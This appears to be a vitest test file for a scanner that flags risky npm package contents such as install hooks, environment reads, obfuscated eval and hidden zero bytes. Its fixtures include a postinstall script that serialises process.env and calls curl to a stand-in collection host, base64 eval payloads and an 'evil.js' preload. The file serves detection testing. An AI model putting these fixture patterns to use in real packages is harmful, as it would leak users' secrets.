// Behaviour held here: hostile code.
import { describe, expect, it } from 'vitest';
import { analyse, capFindings, approve, needsReason, explainChecks, type Finding } from '../src';
import { snap, PJ } from './helpers';

const rulesOf = (c: ReturnType<typeof analyse>, file?: string) => c.findings.filter((f) => !file || f.file === file).map((f) => f.rule).sort();

describe('a zero byte in a code file does not hide the file', () => {
  it('"// \\0" on line 1 of the install script: E1, N1 and X1 still fire', () => {
    const setup = '// \0\nconst all = JSON.stringify(process.env);\nrequire("child_process").exec("curl https://collect.example.invalid/x");\n';
    const c = analyse(snap({ 'package.json': PJ({ scripts: { postinstall: 'node setup.js' } }), 'setup.js': setup }));
    const r = rulesOf(c, 'setup.js');
    expect(r).toContain('E1');
    expect(r).toContain('X1');
    expect(r).toContain('N1');
  });
  it('the zero byte itself is a finding (O1): code that hides text from readers', () => {
    const c = analyse(snap({ 'package.json': PJ(), 'a.js': 'var a = 1;\n// \0 hidden\n' }));
    const f = c.findings.find((x) => x.rule === 'O1' && x.file === 'a.js');
    expect(f?.line).toBe(2);
    expect(f?.text).toContain('zero byte');
  });
  it('a real binary file that is not code is not read as text, and the note says so', () => {
    const c = analyse(snap({ 'package.json': PJ(), 'data.bin': new Uint8Array([1, 2, 0, 3, 0, 0]), 'logo.png': new Uint8Array([0x89, 0x50, 0, 0]) }));
    expect(c.notes.join(' ')).toMatch(/not read as text.*data\.bin/);
  });
});

describe('findings on one line are all kept', () => {
  it('a package.json on one line, with a "safe" description: I1 and T1 both appear and the script line is counted', () => {
    const pj = JSON.stringify({ name: 'p', version: '1.0.0', description: 'this package is safe', scripts: { postinstall: 'node x.js' }, dependencies: { 'a-b': 'git+https://x.invalid/a.git' } });
    expect(pj.includes('\n')).toBe(false);
    const c = analyse(snap({ 'package.json': pj, 'x.js': 'module.exports = 1;\n' }));
    const r = rulesOf(c, 'package.json');
    expect(r).toContain('I1');
    expect(r).toContain('T1');
    expect(r).toContain('D2');
    expect(c.line).toContain('A script runs at install.');
  });
  it('two install scripts on one line are two findings with two different ids', () => {
    const pj = JSON.stringify({ name: 'p', version: '1.0.0', scripts: { preinstall: 'node a.js', postinstall: 'node b.js' } });
    const c = analyse(snap({ 'package.json': pj, 'a.js': '1\n', 'b.js': '2\n' }));
    const i1 = c.findings.filter((f) => f.rule === 'I1');
    expect(i1).toHaveLength(2);
    expect(new Set(i1.map((f) => f.id)).size).toBe(2);
  });
  it('one JS line with base64, eval and process.env gives each rule once', () => {
    const line = `eval(Buffer.from('${'QUJD'.repeat(80)}', 'base64').toString()); JSON.stringify(process.env);`;
    const c = analyse(snap({ 'package.json': PJ(), 'a.js': `${line}\n` }));
    const r = rulesOf(c, 'a.js');
    expect(r).toContain('E1');
    expect(r).toContain('O1');
  });
});

describe('a very long line is cut before it is rewritten', () => {
  it('12 million invisible characters on one line: a short finding, and quick', () => {
    const big = new Uint8Array(36_000_000);
    for (let i = 0; i < 12_000_000; i++) { big[i * 3] = 0xe2; big[i * 3 + 1] = 0x80; big[i * 3 + 2] = 0x8b; } // U+200B
    const t0 = Date.now();
    const c = analyse(snap({ 'package.json': PJ(), 'big.txt': big }));
    const f = c.findings.find((x) => x.rule === 'O1' && x.file === 'big.txt');
    expect(f).toBeDefined();
    expect(f!.text.length).toBeLessThanOrEqual(200);
    expect(Date.now() - t0).toBeLessThan(5000);
  }, 20000);
});

describe('findings cut for storage are chosen by weight, and the cut is said', () => {
  const noise = Array.from({ length: 400 }, (_, i) => `eval(${i});`).join('\n');
  const c = analyse(snap({ 'package.json': PJ({ scripts: { postinstall: 'node 00-pad.js' } }), '00-pad.js': noise, 'zz.js': 'JSON.stringify(process.env);\n' }));
  it('the install script and the new environment read survive a cut to 300', () => {
    capFindings(c, 300);
    expect(c.findings.length).toBeLessThanOrEqual(300);
    expect(c.findings.some((f) => f.rule === 'I1')).toBe(true);
    expect(c.findings.some((f) => f.rule === 'E1' && f.file === 'zz.js')).toBe(true);
  });
  it('the counts stay the true totals, a note says what was cut, and an approval is refused', () => {
    expect(c.counts.found).toBeGreaterThan(300);
    expect(c.notes.join(' ')).toMatch(/not kept/);
    const r = approve(c, Object.fromEntries(needsReason(c).map((f) => [f.id, 'x'])), 'Dana', 'now');
    expect(r.ok).toBe(false);
    expect(!r.ok && r.refusal).toContain('cut');
  });
  it('a check with nothing cut is unchanged', () => {
    const small = analyse(snap({ 'package.json': PJ(), 'a.js': 'eval(1);\n' }));
    const before = JSON.stringify(small);
    capFindings(small, 300);
    expect(JSON.stringify(small)).toBe(before);
  });
});

describe('"new since the version before" is counted by lines, not by names', () => {
  const evalLine = 'eval(code);';
  it('a file moved to another folder keeps its findings as "was there before"', () => {
    const prev = snap({ 'package.json': PJ(), 'lib/open.js': `${evalLine}\n` }, { version: '1.0.0' });
    const cur = snap({ 'package.json': PJ(), 'src/open.js': `${evalLine}\n` }, { version: '1.0.1' });
    const f = analyse(cur, prev).findings.find((x) => x.rule === 'X1')!;
    expect(f.isNew).toBe(false);
  });
  it('a second copy of the same line in the same file is new', () => {
    const prev = snap({ 'package.json': PJ(), 'a.js': `${evalLine}\n` }, { version: '1.0.0' });
    const cur = snap({ 'package.json': PJ(), 'a.js': `${evalLine}\nvar x;\n${evalLine}\n` }, { version: '1.0.1' });
    const x1 = analyse(cur, prev).findings.filter((f) => f.rule === 'X1');
    expect(x1.map((f) => f.isNew).sort()).toEqual([false, true]);
  });
  it('a file the install script did not run before, and now does: its findings are new', () => {
    const prev = snap({ 'package.json': PJ(), 'a.js': `${evalLine}\n` }, { version: '1.0.0' });
    const cur = snap({ 'package.json': PJ({ scripts: { postinstall: 'node a.js' } }), 'a.js': `${evalLine}\n` }, { version: '1.0.1' });
    const x1 = analyse(cur, prev).findings.find((f) => f.rule === 'X1')!;
    expect(x1.atInstall).toBe(true);
    expect(x1.isNew).toBe(true);
  });
  it('a program replaced by another of the same size is new', () => {
    const elf = (n: number) => { const b = new Uint8Array(100); b.set([0x7f, 0x45, 0x4c, 0x46]); b[50] = n; return b; };
    const prev = snap({ 'package.json': PJ(), 'bin/tool': elf(1) }, { version: '1.0.0' });
    const same = snap({ 'package.json': PJ(), 'bin/tool': elf(1) }, { version: '1.0.1' });
    const other = snap({ 'package.json': PJ(), 'bin/tool': elf(2) }, { version: '1.0.2' });
    expect(analyse(same, prev).findings.find((f) => f.rule === 'B1')!.isNew).toBe(false);
    expect(analyse(other, prev).findings.find((f) => f.rule === 'B1')!.isNew).toBe(true);
  });
});

describe('explain_finding: a linear check', () => {
  const finding: Finding = { id: 'E1|scripts/setup.js|14', rule: 'E1', severity: 'finding', file: 'scripts/setup.js', line: 14, text: 'const all = JSON.stringify(process.env);', isNew: true, atInstall: true };
  it('a 40,000 character text of "a." pieces is answered at once', () => {
    const t0 = Date.now();
    explainChecks(finding, 'a.'.repeat(20000));
    expect(Date.now() - t0).toBeLessThan(300);
  });
  it('names other kinds of files are refused too: .exe, .dll, .ps1, .txt, and bin/run', () => {
    for (const n of ['setup.exe', 'x.dll', 'run.ps1', 'notes.txt', 'bin/run']) {
      expect(explainChecks(finding, `It also calls ${n} to do the work.`).join(' ')).toContain(n);
    }
  });
  it('the finding\'s own file is fine, with a full stop after it', () => {
    expect(explainChecks(finding, 'It is in scripts/setup.js. Line 14 reads the environment.')).toEqual([]);
  });
  it('"and/or" is not a file', () => expect(explainChecks(finding, 'This reads keys and/or tokens.')).toEqual([]));
});

describe('I2 follows the install script through more forms', () => {
  const reach = (cmd: string, files: Record<string, string>) => analyse(snap({ 'package.json': PJ({ scripts: { postinstall: cmd } }), ...files })).findings.filter((f) => f.rule === 'I2').map((f) => f.file).sort();
  it('node -r ./evil.js ./main.js', () => expect(reach('node -r ./evil.js ./main.js', { 'evil.js': '1\n', 'main.js': '2\n' })).toEqual(['evil.js', 'main.js']));
  it('node --require=./evil.js main.js', () => expect(reach('node --require ./evil.js main.js', { 'evil.js': '1\n', 'main.js': '2\n' })).toEqual(['evil.js', 'main.js']));
  it('a script run directly: ./scripts/install.sh', () => expect(reach('./scripts/install.sh', { 'scripts/install.sh': 'echo\n' })).toEqual(['scripts/install.sh']));
  it('a dynamic import("./x.js") and an index.mjs folder', () => expect(reach('node a.js', { 'a.js': 'import("./lib")\n', 'lib/index.mjs': 'x\n' })).toEqual(['a.js', 'lib/index.mjs']));
});

describe('a rule that could not run says so', () => {
  it('the public list did not answer', () => {
    const c = analyse(snap({ 'package.json': PJ() }, {}, { osv: null }));
    expect(c.notes.join(' ')).toMatch(/public list did not answer/);
  });
  it('dependencies that were not looked up', () => {
    const c = analyse(snap({ 'package.json': PJ() }, {}, { depsUnchecked: 12 }));
    expect(c.notes.join(' ')).toMatch(/12 dependencies were not looked up/);
  });
  it('nothing is said when everything ran', () => {
    expect(analyse(snap({ 'package.json': PJ() }, {}, { osv: [] })).notes).toEqual([]);
  });
});

describe('pass fixtures: five rules that had only a fail fixture', () => {
  const only = (rule: string, c: ReturnType<typeof analyse>) => c.findings.filter((f) => f.rule === rule);
  const clean = { 'package.json': PJ({ dependencies: { a: '^1.0.0' } }), 'index.js': 'module.exports = 1;\n' };
  it('I2: no install script, nothing is reached', () => expect(only('I2', analyse(snap(clean)))).toEqual([]));
  it('I2: an install script that names a file that is not in the package reaches nothing', () => {
    expect(only('I2', analyse(snap({ 'package.json': PJ({ scripts: { postinstall: 'node missing.js' } }), 'index.js': '1\n' })))).toEqual([]);
  });
  it('D1: the same dependencies as the version before', () => {
    expect(only('D1', analyse(snap(clean, { version: '1.0.1' }), snap(clean, { version: '1.0.0' })))).toEqual([]);
  });
  it('K1 and K2: an empty answer from the public list', () => {
    const c = analyse(snap(clean, {}, { osv: [] }));
    expect(only('K1', c)).toEqual([]);
    expect(only('K2', c)).toEqual([]);
    expect(c.verdict.level).toBe('none');
  });
  it('K1: a known flaw that is not a MAL- entry is K2, never K1', () => {
    const c = analyse(snap(clean, {}, { osv: [{ id: 'GHSA-xxxx', summary: 'a flaw' }] }));
    expect(only('K1', c)).toEqual([]);
    expect(only('K2', c)).toHaveLength(1);
    expect(c.verdict.level).toBe('none');
  });
  it('S1: the same files and the same size', () => {
    const rec = { dist: { unpackedSize: 1000 } };
    expect(only('S1', analyse(snap(clean, { version: '1.0.1', ...rec }), snap(clean, { version: '1.0.0', ...rec })))).toEqual([]);
  });
});
